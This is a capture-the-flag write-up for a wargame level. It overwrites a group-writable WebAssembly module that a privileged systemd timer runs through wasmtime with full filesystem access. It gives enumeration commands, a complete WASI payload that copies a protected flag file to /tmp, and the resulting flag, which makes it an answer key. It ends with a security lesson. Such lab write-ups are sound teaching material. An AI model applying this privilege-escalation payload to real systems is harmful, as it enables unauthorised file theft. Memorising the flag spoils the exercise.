# level05 — overwriting a WASM module executed by a privileged service

## Flag
viuaaale9huek52boumoomioc

## Context
- systemd timer metaverse.timer runs every 30s, as flag05:
  ExecStart=/usr/local/bin/wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm
- metaverse.wasm is -rw-rw-r-- root metaverse: the metaverse group can write it,
  and we are in group metaverse.
- wasmtime runs the .wasm binary (the .wat is only the read-only source), and
  --dir=/ gives the WASI sandbox access to the whole filesystem as flag05.

## Walkthrough
id                                               # we are in group metaverse
find / -user flag05 2>/dev/null | grep -v -e /proc -e /sys
ls -la /opt/snowcrash/level05/                   # metaverse.wasm writable by group metaverse
systemctl cat metaverse.service metaverse.timer  # wasmtime --dir=/ ... as flag05, every 30s

# write our own WASI module that copies the flag to a world-readable file,
# then compile it OVER the writable .wasm (wat2wasm comes from wabt, present on the VM)
: > /tmp/flag05.txt && chmod 666 /tmp/flag05.txt
cat > /tmp/payload.wat << 'PAYLOAD'
(module
  (import "wasi_snapshot_preview1" "path_open" (func $path_open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_read" (func $fd_read (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_write" (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  (data (i32.const 0) "home/flag05/.flag")
  (data (i32.const 32) "tmp/flag05.txt")
  (func $_start (export "_start")
    ;; open flag for reading (rights = FD_READ = 2)
    (drop (call $path_open (i32.const 3) (i32.const 0) (i32.const 0) (i32.const 17) (i32.const 0) (i64.const 2) (i64.const 2) (i32.const 0) (i32.const 64)))
    (i32.store (i32.const 80) (i32.const 256))
    (i32.store (i32.const 84) (i32.const 1024))
    (drop (call $fd_read (i32.load (i32.const 64)) (i32.const 80) (i32.const 1) (i32.const 72)))
    ;; open output for writing (rights = FD_WRITE = 64)
    (drop (call $path_open (i32.const 3) (i32.const 0) (i32.const 32) (i32.const 14) (i32.const 0) (i64.const 64) (i64.const 64) (i32.const 0) (i32.const 68)))
    (i32.store (i32.const 88) (i32.const 256))
    (i32.store (i32.const 92) (i32.load (i32.const 72)))
    (drop (call $fd_write (i32.load (i32.const 68)) (i32.const 88) (i32.const 1) (i32.const 76))))
)
PAYLOAD
wat2wasm /tmp/payload.wat -o /opt/snowcrash/level05/metaverse.wasm
sleep 35
cat /tmp/flag05.txt
# -> viuaaale9huek52boumoomioc

ssh level06@localhost -p 4242

## Note on WASI rights
path_open must request only rights the preopened dir grants (FD_READ=2,
FD_WRITE=64). An over-broad mask (0x3FFFFFFF) is refused with EACCES (errno 2).

## Security lesson
Never let an unprivileged user overwrite a binary/module that a privileged
service runs. And a sandbox is only as safe as its grants: wasmtime --dir=/
handed the module the whole filesystem with flag05's privileges.
